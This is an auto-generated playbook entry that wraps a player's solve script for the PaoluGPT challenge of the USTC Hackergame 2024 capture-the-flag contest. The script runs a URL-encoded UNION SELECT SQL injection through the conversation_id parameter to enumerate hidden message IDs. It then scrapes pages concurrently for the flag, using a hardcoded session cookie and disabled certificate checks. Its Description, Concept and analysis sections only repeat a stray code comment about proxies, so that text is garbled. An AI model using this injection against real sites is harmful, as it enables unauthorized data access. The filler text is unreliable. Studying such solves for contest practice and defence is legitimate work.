# PaoluGPT

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-00F15A631AE1FCEC`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/Jemmy/PaoluGPT/solve.py
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/Jemmy/PaoluGPT/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

proxies = { "http": "http://127.0.0.1:8888/", "https": "http://127.0.0.1:8888/", } Function to perform the request

## Concept

proxies = { "http": "http://127.0.0.1:8888/", "https": "http://127.0.0.1:8888/", } Function to perform the request

## Objective

Use the documented PaoluGPT script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- PaoluGPT
- miscellaneous

## Phases

### analysis: Review the documented script

proxies = { "http": "http://127.0.0.1:8888/", "https": "http://127.0.0.1:8888/", } Function to perform the request

**Expected:** The script's inputs and assumptions match the target.

### exploitation: PaoluGPT

Run the documented PaoluGPT script with challenge-specific values.

```python
import requests
import json
import re
from tqdm import tqdm
from concurrent.futures import ThreadPoolExecutor, as_completed

#proxies = { "http": "http://127.0.0.1:8888/", "https": "http://127.0.0.1:8888/", }
proxies = {}
cookie = { "session": "eyJ0b2tlbiI6IjE0MTE6TUVRQ0lBcGxGTXJsT2NTR2l1eXZYYkQydmlYa1plbCtZdExtT0J6VVhqNDgrcnpYQWlCclgyQy94UkxJeGhBbitUSllVc1F0R0VEenBsZXVsRUZXenlpamVid1RYQT09In0.ZyXSeA.TGczyhL7Skc6GXf8pd9jegGaSO8"}

base_url = 'https://chal01-97zei55a.hack-challenge.lug.ustc.edu.cn:8443'

result = requests.get(base_url + '/list', cookies=cookie, proxies=proxies, json={}, verify=False).text

links = set(re.findall(r'a href="(.*?)"', result))

result2 = requests.get(base_url + '/view?conversation_id=%27%20UNION%20SELECT%20(SELECT%20GROUP_CONCAT(id)%20FROM%20messages),%272', cookies=cookie, proxies=proxies, json={}, verify=False).text
result2 = result2[result2.find('聊天记录：') + 9:result2.find('')].split(',')

for url in result2:
    if '/view?conversation_id=' + url not in links:
        print(url)

# Function to perform the request
def fetch_link(link):
    try:
        result = requests.get(base_url + link, cookies=cookie, json={}).text
        if 'flag' in result or 'FLAG' in result or 'Zmxh' in result:
            return result
    except Exception as e:
        return None  # Handle exceptions as needed

# List of links to process
links_to_process = links[2:]

# Using ThreadPoolExecutor for concurrent requests
with ThreadPoolExecutor(max_workers=10) as executor:  # Adjust max_workers as needed
    futures = {executor.submit(fetch_link, link): link for link in links_to_process}

    for future in tqdm(as_completed(futures), total=len(futures)):
        result = future.result()
        if result:
            print(result)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/Jemmy/PaoluGPT/solve.py`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/Jemmy/PaoluGPT/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
